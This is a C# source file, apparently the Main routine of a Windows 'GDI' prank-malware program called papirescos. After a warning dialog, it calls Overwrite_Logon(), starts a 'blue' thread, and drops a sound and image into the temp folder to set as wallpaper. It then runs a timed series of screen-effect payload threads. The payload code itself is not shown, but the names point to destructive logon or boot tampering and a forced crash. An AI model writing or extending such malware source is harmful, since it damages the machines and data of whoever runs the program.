using System;
using System.Drawing;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.Windows.Forms;
using static papirescos.system_payloads;
using static papirescos.threads;
using System.IO;
using System.Media;
using Vanara.PInvoke;
using static Vanara.PInvoke.User32;
using static Vanara.PInvoke.Kernel32;
using static Vanara.PInvoke.Gdi32;
namespace papirescos
{
    class Main_
    {

        public static bool result;
        public static void Main()
        {
            Application.EnableVisualStyles();
            Application.SetCompatibleTextRenderingDefault(false);
            Warn warning = new Warn();
            Application.Run(warning);
            if (result)
            {
                Overwrite_Logon();
                blue.Start();
                // EXTRACT PROGRAMS
                Extract("papirescos", Path.GetTempPath(), "Resources", "yay.wav");
                Extract("papirescos", Path.GetTempPath(), "Resources", "maconha.png");
                // ----------------
                Bitmap bmp = new Bitmap(Path.Combine(Path.GetTempPath(), "maconha.png"));
                bmp.Save(Path.Combine(Path.GetTempPath(), "mac.bmp"), System.Drawing.Imaging.ImageFormat.Bmp);
                wallpaper();
                SoundPlayer player = new SoundPlayer(Path.Combine(Path.GetTempPath(),"yay.wav"));
                player.Play();
                Sleep(3000);
                navTabs.Start();
                Sleep(7000);
                GDI1.Start();
                Sleep(9000);
                GDI2.Start();
                Sleep(14000);
                GDI3.Start();
                Sleep(13000);
                GDI4.Start();
                Sleep(12000);
                GDI5.Start();
                Sleep(23000);
                Environment.Exit(0);
            }
        }
    }
}
